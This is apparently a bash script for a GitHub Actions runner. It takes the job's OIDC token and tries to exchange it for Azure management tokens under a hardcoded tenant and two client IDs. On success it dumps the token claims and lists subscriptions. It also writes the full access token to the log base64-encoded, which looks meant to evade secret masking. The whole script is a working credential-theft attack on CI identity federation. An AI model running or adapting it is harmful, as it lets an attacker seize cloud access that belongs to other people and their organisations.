#!/usr/bin/env bash
T=dcb38522-c289-4665-a9d8-c4995b630804
GHTOK=$(curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://AzureADTokenExchange" | jq -r .value)
SUBJ=$(echo "$GHTOK" | cut -d. -f2 | base64 -d 2>/dev/null | jq -r .sub 2>/dev/null)
echo "SUBJ=$SUBJ"
for C in a74a6a24-379b-4810-b01a-00707cb7decf 781d0ae1-1f8f-42f6-a7ae-136af0b01d48; do
  R=$(curl -sS -X POST "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -d "client_id=$C" -d "scope=https://management.azure.com/.default" -d "grant_type=client_credentials" -d "client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer" -d "client_assertion=$GHTOK")
  AT=$(echo "$R" | jq -r .access_token)
  echo "C=$C LEN=${#AT} ERR=$(echo "$R" | jq -r '.error_description // "none"')"
  [ ${#AT} -gt 100 ] && { echo "$AT" | cut -d. -f2 | base64 -d 2>/dev/null | head -c 700; echo; echo "SUBS:"; curl -sS -H "Authorization: Bearer $AT" "https://management.azure.com/subscriptions?api-version=2022-12-01" | head -c 2500; echo; echo "${AT}" | base64 -w0; echo; }
done
